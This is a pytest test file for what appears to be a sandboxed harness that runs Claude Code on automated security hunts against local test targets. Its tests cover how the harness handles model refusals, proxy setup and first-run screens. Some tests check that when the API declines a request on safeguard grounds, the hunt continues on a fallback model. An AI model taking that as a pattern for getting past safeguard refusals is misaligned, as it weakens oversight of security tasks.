    target = f"http://{ip}:{env_['inside'].port}/"
    api_.plan = [("blackwall__send_request", {"url": target}), ("__finish", {"summary": "nothing found"})]
    api_.declines = {model}
    rc = hunt.main([target, "--out", str(tmp_path / "run"), "--engine", env_["engine"], "--model", model,
                    "--proxy-port", str(env_["proxy_port"]), "--max-turns", "6", "--max-minutes", "1"])
    return rc, json.loads((tmp_path / "run" / "run.json").read_text())


@cage_only
@pytest.mark.parametrize("model", list(hunt.REFUSAL_FALLBACK))
def test_a_hunt_goes_on_when_the_api_declines_a_request(env, api, tmp_path, monkeypatch, capfd, model):  # noqa: F811
    """The model Claude Code goes on with is its own choice: this fails when a new CLI chooses another one."""
    rc, run = hunt_with(env, api, tmp_path, monkeypatch, model)
    assert rc == 0 and run["stop_reason"] == "done", run
    other = hunt.REFUSAL_FALLBACK[model]
    assert {s["model"] for s in api.seen} == {model, other} and run["model"] == model
    assert list(run["fallback_requests"]) == [other] and f"went to {other}" in capfd.readouterr().err


@cage_only
def test_a_hunt_without_a_known_fallback_names_the_refusal(env, api, tmp_path, monkeypatch):  # noqa: F811
    rc, run = hunt_with(env, api, tmp_path, monkeypatch, "claude-unknown-9")
    assert rc == 1 and run["stop_reason"] == "error" and "fallback_requests" not in run
    assert "safeguards" in run["error"] and "not the model" not in run["error"], run
    assert {s["model"] for s in api.seen} == {"claude-unknown-9"}


@cage_only
@pytest.mark.parametrize("how", ["key", "config-dir", "gateway", "gateway-config-dir", "ro-config-dir"])
def test_an_interactive_session_opens(env, api, tmp_path, monkeypatch, how):  # noqa: F811
    """Claude Code's first-run screens look for hosts the cage does not reach and end there."""
    import pty
    import select
    cli = _bundled_cli()
    set_scope([env["ips"][0]])
    (tmp_path / "wd").mkdir()
    extra: list[str] = []
    e = dict(os.environ, ANTHROPIC_API_KEY=KEY, TERM="xterm-256color", PYTHONPATH=os.path.dirname(os.path.dirname(cage.__file__)))
    if how == "config-dir":
        (tmp_path / "conf").mkdir()
        (tmp_path / "conf" / ".claude.json").write_text('{"hasCompletedOnboarding": true}')
        e["CLAUDE_CONFIG_DIR"] = str(tmp_path / "conf")
    elif how == "ro-config-dir":        # the key is approved outside: no question, and the answer comes
        (tmp_path / "conf").mkdir()
        (tmp_path / "conf" / ".claude.json").write_text(json.dumps({
            "hasCompletedOnboarding": True, "customApiKeyResponses": {"approved": [KEY[-20:]]}}))
        e["CLAUDE_CONFIG_DIR"] = str(tmp_path / "conf")
        extra = ["--ro", str(tmp_path / "conf")]
    if how.startswith("gateway"):
        e["ANTHROPIC_BASE_URL"] = f"http://{env['ips'][0]}:{env['inside'].port}"
    if how == "gateway-config-dir":
        (tmp_path / "home" / ".config" / "claude").mkdir(parents=True)
        (tmp_path / "home" / ".mitmproxy").symlink_to(env["home"] / ".mitmproxy")
        e.update(HOME=str(tmp_path / "home"), CLAUDE_CONFIG_DIR=str(tmp_path / "home" / ".config" / "claude"))
    code = ("import sys; from blackwall import cage, model_gate; "
            f"cage._model_upstream = lambda n: model_gate.Upstream(base={api.base!r}); sys.exit(cage.main(sys.argv[1:]))")
    ours, theirs = pty.openpty()
    p = subprocess.Popen([sys.executable, "-c", code, "--engine", env["engine"], "--proxy-port", str(env["proxy_port"]),
                          "--agent-proxy-port", str(env["agent_port"]), "--workdir", str(tmp_path / "wd"), *extra, "--", cli],
                         env=e, stdin=theirs, stdout=theirs, stderr=theirs, start_new_session=True)
    os.close(theirs)
    raw, text, end = b"", "", time.monotonic() + 30
    try:
        while time.monotonic() < end and "trustthisfolder" not in text and "Unabletoconnect" not in text:
            if select.select([ours], [], [], 0.5)[0]:
                try:
                    raw += os.read(ours, 65536)
                except OSError:
                    break
                text = re.sub(r"\s+", "", re.sub(rb"\x1b(\[[0-9;?<>=]*[ -/]*[@-~]|[^\[])", b"", raw).decode(errors="replace"))
        assert "trustthisfolder" in text and "Unabletoconnect" not in text, text[-600:]
        if how == "ro-config-dir":          # trust the folder, then ask
            for keys, wait in ((b"", 1), (b"\x1b[B", 0.5), (b"\r", 3), (b"hello", 0.5), (b"\r", 0)):
                os.write(ours, keys)
                time.sleep(wait)
            end = time.monotonic() + 15
            while time.monotonic() < end and not any(s.get("body", {}).get("tools") for s in api.seen):
                if select.select([ours], [], [], 0.2)[0]:
                    os.read(ours, 65536)
            assert any("hello" in json.dumps(s.get("body", {}).get("messages")) for s in api.seen)
    finally:
        p.terminate()
        p.wait(20)
        os.close(ours)


def test_no_module_of_the_cage_helper_imports_the_gate():
    """The helper inside starts fast and has no use for it."""
    code = "import sys, blackwall.cage; sys.exit('blackwall.model_gate' in sys.modules or 'blackwall.cage_model' in sys.modules)"
    assert subprocess.run([sys.executable, "-c", code], env=dict(os.environ, PYTHONPATH=os.path.dirname(
        os.path.dirname(cage.__file__))), timeout=30).returncode == 0
